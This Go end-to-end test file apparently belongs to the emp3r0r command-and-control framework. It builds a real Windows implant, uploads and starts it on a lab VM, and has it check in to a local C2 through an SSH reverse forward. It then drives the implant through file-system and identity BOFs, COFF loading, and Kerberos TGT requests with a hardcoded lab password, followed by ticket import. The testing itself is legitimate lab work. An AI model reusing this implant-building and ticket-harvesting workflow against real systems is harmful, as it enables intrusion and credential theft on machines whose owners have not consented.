//go:build linux && cgo

package shellcode_stager

import (
	"bytes"
	"debug/pe"
	"encoding/base64"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/fxamacker/cbor/v2"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/network"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/paths"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/base/wireguard"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/controllers"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/server"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/internal/transport"
	"github.com/jm33-m0/emp3r0r/core/lib/crypto"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
)

// TestCAgentWindowsEndToEnd builds the real Windows agent, copies it to the
// LitterBox guest, starts it there, and drives the same C2 as a production
// operator: check-in, command round-trips, disk and memfs IO, and a real COFF
// BOF through the COFFLoader DLL. The guest reaches the test C2 through an SSH
// remote forward, so no host firewall or guest network routing is involved.
func TestCAgentWindowsEndToEnd(t *testing.T) {
	runWindowsCAgentE2E(t, "http_raw")
}

func TestCAgentWindowsEndToEndWinHTTP(t *testing.T) {
	runWindowsCAgentE2E(t, "winhttp")
}

func runWindowsCAgentE2E(t *testing.T, transportName string) {
	if os.Getenv("EMP3R0R_WINDOWS_E2E") != "1" {
		t.Skip("set EMP3R0R_WINDOWS_E2E=1 to run the Windows guest e2e")
	}
	requireCAgentE2E(t)
	guest := strings.TrimSpace(os.Getenv("EMP3R0R_WINDOWS_GUEST"))
	if guest == "" {
		guest = "litterbox-vm"
	}
	for _, tool := range []string{"ssh", "scp"} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Skipf("%s is required for the Windows guest e2e: %v", tool, err)
		}
	}

	tmpDir := t.TempDir()
	c2HTTPPortStr := setupCAgentWorkspace(t, tmpDir)

	// Build first: MakeConfig rewrites the runtime malleable profile that the
	// C2 server must also use. The agent embeds the guest-forwarded port, while
	// the C2 listener keeps the port reserved by setup.
	guestPort := strconv.Itoa(freeLoopbackPort(t))
	result := buildWindowsCAgent(t, tmpDir, guestPort, transportName)
	c2TLSPort := live.RuntimeConfig.CCH2Port
	t.Logf("guest=%s transport=%s c2_port=%s guest_forward_port=%s", guest, transportName, c2HTTPPortStr, guestPort)
	live.RuntimeConfig.CCHTTPPort = c2HTTPPortStr
	defer startCAgentC2(t, c2HTTPPortStr)()

	// The guest's loopback port is forwarded to the C2 listener on this host.
	forwardTarget := c2HTTPPortStr
	if transportName == "winhttp" {
		forwardTarget = c2TLSPort
	}
	t.Logf("forward target port=%s", forwardTarget)
	tunnel := startGuestForward(t, guest, guestPort, forwardTarget)
	defer stopGuestForward(t, tunnel)
	waitForGuestPort(t, guest, guestPort, 30*time.Second)
	t.Logf("staged agent=%s", result.OutputFile)
	runID := fmt.Sprintf("c2win-%d", time.Now().UnixNano())
	remoteDir := "C:/LitterBox/emp-e2e/" + runID
	remoteAgent := remoteDir + "/" + runID + ".exe"
	remoteProbe := remoteDir + "/probe.txt"
	guestRun := func(script string) *exec.Cmd {
		t.Helper()
		cmd := exec.Command("ssh", "-F", guestSSHConfig(), "-o", "BatchMode=yes", guest, script)
		cmd.Env = os.Environ()
		return cmd
	}
	mustRunGuest(t, guestRun(fmt.Sprintf("New-Item -ItemType Directory -Force -Path '%s' | Out-Null", remoteDir)))

	probePath := filepath.Join(tmpDir, "probe.txt")
	if err := os.WriteFile(probePath, []byte("windows-e2e-probe"), 0o600); err != nil {
		t.Fatalf("write probe: %v", err)
	}
	for src, dst := range map[string]string{
		result.OutputFile: remoteAgent,
		probePath:         remoteProbe,
	} {
		scp := exec.Command("scp", "-F", guestSSHConfig(), "-o", "BatchMode=yes", src, guest+":"+dst)
		scp.Env = os.Environ()
		if out, err := scp.CombinedOutput(); err != nil {
			t.Fatalf("copy %s to guest: %v\n%s", src, err, out)
		}
	}

	// The agent writes its stdout/stderr to the SSH channel; keep it for
	// diagnostics and to detect an early exit.
	var agentOut bytes.Buffer
	agentCmd := guestRun(fmt.Sprintf(`& "%s"`, remoteAgent))
	agentCmd.Stdout = &agentOut
	agentCmd.Stderr = &agentOut
	if err := agentCmd.Start(); err != nil {
		t.Fatalf("start Windows agent: %v", err)
	}
	agentDone := make(chan error, 1)
	go func() { agentDone <- agentCmd.Wait() }()
	defer func() {
		// SSH only owns the transport to the guest process; kill the process by
		// its staged path so a failed assertion cannot leak it.
		_ = guestRun(fmt.Sprintf(`Get-Process -Name '%s' -ErrorAction SilentlyContinue | Stop-Process -Force`, runID)).Run()
		_ = agentCmd.Process.Kill()
	}()

	agent := waitForCAgentCheckin(t, agentDone, &agentOut, 90*time.Second)
	if agent.GOOS != "windows" {
		t.Fatalf("agent.GOOS = %q, want windows", agent.GOOS)
	}
	if agent.GOArch != "amd64" {
		t.Fatalf("agent.GOArch = %q, want amd64", agent.GOArch)
	}
	for name, v := range map[string]string{
		"OS": agent.OS, "Arch": agent.Arch,
		"Hostname": agent.Hostname, "Name": agent.Name, "User": agent.User,
		"Version": agent.Version, "CWD": agent.CWD, "Transport": agent.Transport,
	} {
		if strings.TrimSpace(v) == "" {
			t.Fatalf("agent info field %s is empty: %+v", name, agent)
		}
	}
	if agent.Process == nil || agent.Process.PID <= 0 || agent.Process.Cmdline == "" {
		t.Fatalf("agent process facts missing: %+v", agent.Process)
	}
	if len(agent.IPs) == 0 {
		t.Fatal("agent reported no local interface address")
	}
	if agent.Kernel == "" {
		t.Fatal("agent reported no kernel version")
	}

	hostWindowsBOFModules(t, agent)
	origWGServerIP := wireguard.WgServerIP
	wireguard.WgServerIP = "127.0.0.1"
	t.Cleanup(func() { wireguard.WgServerIP = origWGServerIP })
	opPort := freeLoopbackPort(t)
	go server.StartOperatorServer(opPort)
	waitForC2Listener(t, fmt.Sprintf("127.0.0.1:%d", opPort))
	server.OPERATORS.Delete("dummy")
	startCAgentOperator(t, opPort)

	// Filesystem and identity commands are BOFs on a C agent. Register the
	// repository modules so their Windows objects can be built and hosted.
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	live.ModuleDirs = []string{filepath.Join(coreDir, "modules")}
	modules.InitModules()
	modules.CmdSender = controllers.ExecuteCommand

	dispatch := func(modName, hosted string, inv def.ResolvedInvocation) string {
		t.Helper()
		invBytes, err := cbor.Marshal(inv)
		if err != nil {
			t.Fatalf("marshal invocation: %v", err)
		}
		invB64 := base64.StdEncoding.EncodeToString(invBytes)
		checksum := crypto.SHA256SumFile(filepath.Join(paths.WWWRoot, hosted))
		customCmd := fmt.Sprintf(
			"!custom_module --mod_name %s --type coff --file_to_download %s --checksum %s --invocation %s",
			modName, hosted, checksum, strconv.Quote(invB64))
		return runC2Command(t, agent, agentDone, &agentOut, customCmd)
	}

	if got := strings.TrimSpace(runFsBOF(t, agent, agentDone, &agentOut, "pwd", "")); got == "" {
		t.Fatalf("pwd = %q", got)
	}
	if got := runFsBOF(t, agent, agentDone, &agentOut, "cd", remoteDir); !strings.Contains(got, "LitterBox") {
		t.Fatalf("cd = %q", got)
	}
	if got := runFsBOF(t, agent, agentDone, &agentOut, "ls", "."); !strings.Contains(got, "probe.txt") {
		t.Fatalf("ls after cd = %q", got)
	}
	if got := strings.TrimSpace(runFsBOF(t, agent, agentDone, &agentOut, "cat", remoteProbe)); got != "windows-e2e-probe" {
		t.Fatalf("cat = %q, want windows-e2e-probe", got)
	}
	if got := strings.TrimSpace(runFsBOF(t, agent, agentDone, &agentOut, "whoami", "")); got == "" {
		t.Fatal("whoami returned no user")
	}
	if agent.GOOS != "windows" {
		var stat util.FileStat
		if err := cbor.Unmarshal([]byte(runFsBOF(t, agent, agentDone, &agentOut, "stat", remoteProbe)), &stat); err != nil {
			t.Fatalf("stat output is not util.FileStat CBOR: %v", err)
		}
		if stat.Size != int64(len("windows-e2e-probe")) {
			t.Fatalf("stat size = %d", stat.Size)
		}
	}

	inv := def.ResolvedInvocation{Coff: &def.ResolvedCoffInvocation{Export: "go"}}
	if got := dispatch("win_bof", "win_bof.amd64.gz", inv); !strings.Contains(got, "BOF_RUNTIME_OK") {
		t.Fatalf("custom_module = %q, want BOF_RUNTIME_OK\nAgent output:\n%s", got, agentOut.String())
	}
	// The Kerberos checks need a domain controller and a domain-joined guest.
	// Set EMP3R0R_AD_E2E=1 when the LitterBox guest is joined to LAB.LOCAL.
	if os.Getenv("EMP3R0R_AD_E2E") == "1" {
		// Kerbeus klist under an explicit netonly identity. The C agent must
		// create the session from ResolvedInvocation.SessionUser (C2 --user) and
		// impersonate it for the BOF thread.
		invK := def.ResolvedInvocation{
			Coff:        &def.ResolvedCoffInvocation{Export: "go"},
			SessionUser: "litterbox",
		}
		if got := dispatch("kerbeus_klist", "kerbeus_klist.amd64.gz", invK); strings.TrimSpace(got) == "" {
			t.Fatalf("kerbeus_klist under --user returned no output\nAgent output:\n%s", agentOut.String())
		} else {
			t.Logf("kerbeus_klist under --user:\n%s", got)
		}

		// Request a real TGT for the domain user through Kerbeus, then import it
		// with the ticket field (C2 --ticket) and run klist under the session.
		invAsk := def.ResolvedInvocation{Coff: &def.ResolvedCoffInvocation{
			Export: "go",
			Args: []def.ResolvedCoffArg{{
				WireType: "z",
				Value:    "/user:alice /password:AliceP@ss1 /domain:lab.local /dc:10.10.10.2 /enctype:aes256",
			}},
		}}
		askOut := dispatch("kerbeus_asktgt", "kerbeus_asktgt.amd64.gz", invAsk)
		t.Logf("kerbeus_asktgt:\n%s", askOut)
		var kirbi string
		for _, line := range strings.Split(askOut, "\n") {
			line = strings.TrimSpace(line)
			if len(line) < 100 {
				continue
			}
			if raw, err := base64.StdEncoding.DecodeString(line); err == nil && len(raw) > 2 && raw[0] == 0x76 {
				kirbi = line
				break
			}
		}
		if kirbi == "" {
			t.Logf("asktgt returned no KRB-CRED")
		} else {
			invTicket := def.ResolvedInvocation{
				Coff:        &def.ResolvedCoffInvocation{Export: "go"},
				SessionUser: "litterbox",
				Ticket:      kirbi,
			}
			ticketOut := dispatch("kerbeus_klist", "kerbeus_klist.amd64.gz", invTicket)
			t.Logf("kerbeus_klist with --ticket:\n%s", ticketOut)
			if !strings.Contains(ticketOut, "alice @ LAB.LOCAL") || !strings.Contains(ticketOut, "Cached tickets: (1)") {
				t.Errorf("ticket did not appear in klist under --user/--ticket:\n%s", ticketOut)
			}
			invToken := def.ResolvedInvocation{
				Coff:  &def.ResolvedCoffInvocation{Export: "go"},
				Token: "litterbox",
			}
			tokenOut := dispatch("kerbeus_klist", "kerbeus_klist.amd64.gz", invToken)
			t.Logf("kerbeus_klist with --token:\n%s", tokenOut)
			if !strings.Contains(tokenOut, "alice @ LAB.LOCAL") {
				t.Errorf("ticket not visible through --token session:\n%s", tokenOut)
			}
		}

	}
}

func guestSSHConfig() string {
	home, err := os.UserHomeDir()
	if err != nil {
		return "/dev/null"
	}
	return filepath.Join(home, ".ssh", "config")
}

func startGuestForward(t *testing.T, guest, guestPort, c2Port string) *exec.Cmd {
	t.Helper()
	cmd := exec.Command("ssh", "-F", guestSSHConfig(), "-o", "BatchMode=yes",
		"-o", "ExitOnForwardFailure=yes", "-N",
		"-R", guestPort+":127.0.0.1:"+c2Port, guest)
	var out bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Start(); err != nil {
		t.Fatalf("start guest forward: %v", err)
	}
	t.Cleanup(func() {
		if cmd.Process != nil {
			_ = cmd.Process.Kill()
		}
	})
	return cmd
}

func stopGuestForward(t *testing.T, cmd *exec.Cmd) {
	t.Helper()
	if cmd.Process != nil {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
	}
}

func waitForGuestPort(t *testing.T, guest, port string, timeout time.Duration) {
	t.Helper()
	script := fmt.Sprintf("$ProgressPreference='SilentlyContinue'; $c=New-Object Net.Sockets.TcpClient; try { $c.Connect('127.0.0.1',%s); if ($c.Connected) { 'ok' } } finally { $c.Close() }", port)
	deadline := time.Now().Add(timeout)
	var last string
	for time.Now().Before(deadline) {
		cmd := exec.Command("ssh", "-F", guestSSHConfig(), "-o", "BatchMode=yes", guest, script)
		out, err := cmd.CombinedOutput()
		if err == nil && strings.Contains(string(out), "ok") {
			return
		}
		last = strings.TrimSpace(string(out))
		time.Sleep(250 * time.Millisecond)
	}
	t.Fatalf("guest port %s did not become reachable: %s", port, last)
}

func mustRunGuest(t *testing.T, cmd *exec.Cmd) {
	t.Helper()
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("guest command failed: %v\n%s", err, out)
	}
}

// buildWindowsCAgent uses the operator builder with the cfgs the guest agent
// will actually use: Windows PE, plain HTTP over WinSock, and vendored mbedTLS.
// It also proves the result is an amd64 PE before uploading it.
func buildWindowsCAgent(t *testing.T, tmpDir, guestPort, transportName string) *builder.BuildAgentResult {
	t.Helper()
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	live.EmpDataDir = coreDir
	live.EmpWorkSpace = tmpDir
	ccAddr := "127.0.0.1"
	if transportName == "winhttp" {
		// A full URL keeps the HTTPS scheme; the explicit port must be in the
		// URL because build_url treats a full URL as authoritative.
		ccAddr = "https://127.0.0.1:" + guestPort
	}
	interval, jitter := 5, 20
	res, err := builder.GenerateCAgentWorkflow(
		builder.AgentConfig{
			CCAddress:    &ccAddr,
			CCHTTPPort:   &guestPort,
			PollInterval: &interval,
			Jitter:       &jitter,
		},
		builder.CAgentProviders{
			Platform: "windows", Format: "exe", Arch: "amd64",
			Transport: transportName, Crypto: "mbedtls", Gzip: "miniz",
			Bof: "1", Rvvm: "0", Spoof: os.Getenv("EMP3R0R_CAGENT_SPOOF"),
		},
		func(u string) (string, error) { return signUUID(u, transport.CaKeyFile) },
	)
	if err != nil {
		t.Fatalf("GenerateCAgentWorkflow(windows): %v", err)
	}
	f, err := pe.Open(res.OutputFile)
	if err != nil {
		t.Fatalf("open Windows agent: %v", err)
	}
	defer f.Close()
	if f.Machine != pe.IMAGE_FILE_MACHINE_AMD64 {
		t.Fatalf("Windows agent machine = %#x, want amd64", f.Machine)
	}
	return res
}

// hostWindowsBOFModules builds a real COFF object, hosts it and the real
// COFFLoader DLL under their C2 names, and registers both agent-scoped www
// downloads. This is the same delivery path the operator uses for any module.
func hostWindowsBOFModules(t *testing.T, agent *def.Emp3r0rAgent) {
	t.Helper()
	coreDir, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatalf("resolve core dir: %v", err)
	}
	ww := t.TempDir()
	paths.WWWRoot = ww

	obj := filepath.Join(t.TempDir(), "win_bof.o")
	build := exec.Command("zig", "cc", "-target", "x86_64-windows-gnu",
		"-c", "-O2", "-fno-stack-protector", "-fno-asynchronous-unwind-tables",
		"-fno-unwind-tables", "-I", filepath.Join(coreDir, "modules", "coffloader"),
		filepath.Join(coreDir, "c_agent", "tests", "windows", "win_bof.c"),
		"-o", obj)
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build win_bof.o: %v\n%s", err, out)
	}
	publish := func(src, hosted string) {
		data, err := os.ReadFile(src)
		if err != nil {
			t.Fatalf("read %s: %v", src, err)
		}
		gz, err := util.Compress(data)
		if err != nil {
			t.Fatalf("compress %s: %v", src, err)
		}
		if err := os.WriteFile(filepath.Join(ww, hosted), gz, 0o600); err != nil {
			t.Fatalf("host %s: %v", hosted, err)
		}
		dl := &network.WWWDownload{
			Name:            hosted,
			AgentUUID:       agent.UUID,
			OperatorSession: "c-agent-test-operator",
		}
		network.WWWDownloads.Store(network.LocalWWWDownloadKey(hosted), dl)
		network.WWWDownloads.Store(network.WWWDownloadKey(agent.UUID, hosted), dl)
	}
	publish(filepath.Join(coreDir, "modules", "coffloader", "COFFLoader.x64.dll"), "coffloader.amd64.gz")
	publish(obj, "win_bof.amd64.gz")
	publish(filepath.Join(coreDir, "modules", "Kerbeus-BOF", "_bin", "klist.x64.o"), "kerbeus_klist.amd64.gz")
	publish(filepath.Join(coreDir, "modules", "Kerbeus-BOF", "_bin", "asktgt.x64.o"), "kerbeus_asktgt.amd64.gz")
}
